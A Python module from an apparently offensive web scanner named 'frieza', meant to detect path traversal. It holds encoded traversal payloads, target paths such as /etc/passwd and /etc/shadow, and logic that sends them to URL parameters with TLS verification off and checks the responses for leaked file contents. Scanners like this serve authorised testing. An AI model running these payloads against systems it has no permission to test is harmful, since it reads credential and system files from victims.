# ============================================================================
# FILE: frieza/modules/path_traversal.py - COMPLETE VERSION (Detection Module)
# ============================================================================
import requests
import urllib3
import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class PathTraversal:
    """
    Advanced Path Traversal detection module.
    Similar to LFI but focuses on directory traversal attacks.
    """
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Path traversal payloads
        self.traversal_payloads = [
            # Basic traversal
            '../',
            '../../',
            '../../../',
            '../../../../',
            '../../../../../',
            
            # Encoded versions
            '..%2F',
            '..%252F',
            '..%c0%af',
            
            # Double encoding
            '..%255c',
            
            # URL encoded
            '%2e%2e%2f',
            '%2e%2e/',
            
            # Unicode
            '..%c1%9c',
            
            # Backslash (Windows)
            '..\\',
            '..%5c',
        ]
        
        # Target files to test
        self.target_files = {
            'unix': [
                'etc/passwd',
                'etc/shadow',
                'etc/hosts',
                'proc/version',
                'var/log/apache2/access.log'
            ],
            'windows': [
                'windows/win.ini',
                'windows/system32/drivers/etc/hosts',
                'boot.ini'
            ]
        }
        
        # Evidence patterns
        self.evidence = {
            'passwd': r'root:.*?:0:0:',
            'shadow': r'root:\$',
            'win.ini': r'\[fonts\]|\[extensions\]',
            'hosts': r'localhost|127\.0\.0\.1',
            'version': r'Linux version',
            'boot.ini': r'\[boot loader\]'
        }
    
    def check(self):
        """
        Quick check if potentially vulnerable to path traversal.
        
        Returns:
            bool: True if potentially vulnerable
        """
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        # Try common file-related parameters
        test_params = ['file', 'path', 'page', 'include', 'doc', 'document']
        for param in test_params:
            # Try basic traversal to /etc/passwd
            for depth in ['../../../', '../../../../', '../../../../../']:
                payload = f"{depth}etc/passwd"
                test_url = f"{self.url}?{param}={payload}"
                if self._test_single_payload(test_url, 'passwd'):
                    return True
        
        # Test existing parameters
        if params:
            for param_name in params.keys():
                if self._test_parameter(param_name):
                    return True
        
        return False
    
    def _test_parameter(self, param_name):
        """Test a specific parameter for path traversal."""
        # Try different traversal depths with Unix files
        for traversal in self.traversal_payloads[:5]:  # Test first 5
            for file_path in self.target_files['unix'][:2]:  # Test first 2
                payload = f"{traversal * 4}{file_path}"  # 4 levels deep
                modified_url = self._modify_parameter(param_name, payload)
                
                # Determine evidence type
                if 'passwd' in file_path:
                    evidence_type = 'passwd'
                elif 'hosts' in file_path:
                    evidence_type = 'hosts'
                elif 'version' in file_path:
                    evidence_type = 'version'
                else:
                    evidence_type = 'passwd'
                
                if self._test_single_payload(modified_url, evidence_type):
                    return True
        
        return False
    
    def _test_single_payload(self, test_url, evidence_type):
        """Test a single URL/payload combination."""
        try:
            response = self.session.get(test_url, timeout=10, verify=False)
            
            # Check for file contents evidence
            if evidence_type in self.evidence:
                pattern = self.evidence[evidence_type]
                if re.search(pattern, response.text):
                    return True
            
        except Exception:
            pass
        
        return False
    
    def _modify_parameter(self, param_name, payload):
        """Modify a specific parameter with a payload."""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        else:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        return urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
    
    def find_optimal_depth(self):
        """
        Find the optimal traversal depth needed.
        
        Returns:
            int: Number of ../ needed, or -1 if not vulnerable
        """
        for depth in range(1, 10):
            traversal = '../' * depth
            payload = f"{traversal}etc/passwd"
            
            try:
                test_url = f"{self.url}?file={payload}"
                response = self.session.get(test_url, timeout=10, verify=False)
                
                if re.search(self.evidence['passwd'], response.text):
                    return depth
            except:
                continue
        
        return -1  # Not vulnerable or depth > 10